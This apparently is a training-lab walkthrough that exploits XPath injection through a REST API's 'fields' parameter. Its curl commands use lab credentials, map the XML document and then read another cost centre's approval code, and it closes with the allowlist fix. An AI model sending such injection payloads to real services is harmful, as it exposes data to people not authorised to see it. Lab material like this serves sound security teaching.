# REST-03 · Department API: field selection that selects too much

**Goal:** read the budget approval code of the Legal cost centre (CC-700).
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0. **API:** `GET http://127.0.0.1:8780/api/v2/departments/{code}`.

1. Get a token (see REST-01) and ask for a few fields:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" 'http://127.0.0.1:8780/api/v2/departments/LEGAL?fields=name,head,cost-centre'
   ```

2. Each field is evaluated as `string({field})` from the department element. Ask about the document instead:

   ```bash
   curl -s -G -H "Authorization: Bearer $TOKEN" --data-urlencode 'fields=name(/*),name(/*/*[2]),name(/*/*[3]/*)' http://127.0.0.1:8780/api/v2/departments/LEGAL
   ```

   The answer names `intranet`, `announcements` and `cost-centres` (under `finance`).
3. Read the approval code with an absolute path:

   ```bash
   curl -s -G -H "Authorization: Bearer $TOKEN" --data-urlencode "fields=name,/intranet/finance/cost-centres/cost-centre[@code='CC-700']/approval/@code" http://127.0.0.1:8780/api/v2/departments/LEGAL
   ```

   The `AP-…` value is in the JSON. The lab is solved.
4. A comma always starts a new field, so functions with two arguments (`concat`, `substring`) are not available here.
5. The patched build accepts only the five documented field names and answers anything else with a 400.
